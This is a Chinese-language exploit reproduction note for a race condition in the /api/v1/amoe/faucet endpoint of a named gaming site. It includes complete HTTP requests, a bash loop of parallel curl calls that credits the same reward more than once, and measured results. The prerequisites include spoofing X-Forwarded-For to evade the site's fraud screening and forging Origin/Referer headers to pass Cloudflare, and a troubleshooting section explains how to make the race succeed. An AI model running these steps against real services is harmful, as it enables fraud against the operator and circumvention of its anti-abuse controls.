# havanafortuna /api/v1/amoe/faucet 并发竞态重复入账（TOCTOU）

## 原理
faucet 的「账户余额必须为零」校验（BalanceMustBeZero）与入账是两步非原子操作（check-then-act）。
同一 Bearer token 并发提交多个请求时，多个请求可同时通过余额校验并各自入账，单次限额被突破。

## 前置条件
1. 自建测试账号：注册时带 `X-Forwarded-For: 73.162.55.55`（干净住宅 IP）绕过 ipqs 风控
   （机制见同库条目 havanafortuna-signup-xff-ip-spoof-ipqs-riskctl-bypass）。
2. 账号创建满 5 分钟（faucet 有新账号时间门槛）。
3. 目标币种钱包余额为 0（BalanceMustBeZero 前置，code 3130）。
4. 请求需带主域 Origin/Referer 过 Cloudflare 门禁，否则 403。

## 基线：单次领取与面额
POST /api/v1/amoe/faucet HTTP/1.1
Host: api.havanafortuna.com
Origin: https://havanafortuna.com
Referer: https://havanafortuna.com/
Content-Type: application/json
Authorization: Bearer <token>

{"currencyCode":"GC"}

→ 200 {"data":{"success":true,"message":"Faucet availed"},"errors":[]}
GET /api/v1/user → GC 余额 +100。
面额固定取服务端 settings 的 FAUCET.GC=100（可用未授权 /api/v1/settings 读取确认）；
body 里夹带 amount/gc/quantity 会被服务端忽略（实测夹带 999999 仍只入账 100）。

## 竞态复现
对同一 Bearer 并行发 12 个相同请求（1 路阻塞式 curl ×12 并发；半数可夹带
{"amount":999999,"gc":999999,"quantity":999999} 顺带验证金额字段是否可控）：

# bash 示例
TOKEN=$(cat token.txt)
for i in $(seq 1 12); do
  curl -sk -X POST "https://api.havanafortuna.com/api/v1/amoe/faucet" \
    -H "Origin: https://havanafortuna.com" -H "Referer: https://havanafortuna.com/" \
    -H "Content-Type: application/json" -H "Authorization: Bearer $TOKEN" \
    -d '{"currencyCode":"GC"}' &
done; wait

典型结果（实测）：3× 200 {"message":"Faucet availed"}；9× 400 {"error":"BalanceMustBeZero","code":3130}
随后 GET /api/v1/user → GC 余额 300.00（=3×100，应为 100）。

## 判据
- 成立：并发后余额 > 单次面额（如 300 = 3×100）即重复发放落地。
- 对照组（排除其他解释）：串行第二次领取 → 400 BalanceMustBeZero 或 200 但 isAvailable=false
  （timeRemainingForNextFaucet≈24h 冷却）；非并发单发余额恰好 +100；
  夹带 amount=999999 的成功请求也只入账 100（金额字段服务端不采信）。

## 影响面与边界（实测结论）
- 金额字段（amount/gc/quantity）服务端不采信，面额固定 FAUCET.GC=100/次，可竞态成功次数受并发窗口限制（实测 12 发中 3 发成功）。
- GC 为非提现币：POST /api/v1/payment/fyntek/withdraw {"amount":300,"paymentMethod":"SKRILL"}
  → 400 {"error":"InsufficientRedeemableFunds","code":3071}。本漏洞不能直接推进资金链。
- 实际危害：刷号无限/多次增发金币、排行榜与返水/资源消耗类业务滥用；
  若目标存在 GC→提现币兑换通道则可升级为资金面问题（本目标实测不可提现）。

## 失败时常见原因
- 目标币种余额非 0：先清零（消费/转换），否则全部 400 BalanceMustBeZero(3130)。
- 账号注册不满 5 分钟，或 24h faucet 冷却未过：faucet 直接拒绝。
- Origin/Referer 未带主域：Cloudflare 门禁 403。
- 只打出 1 个 200：并发窗口没打进，增大并发数或进一步缩短请求间隔重试；
  若服务端已加锁/队列化则此路不通（属已修复，非参数问题）。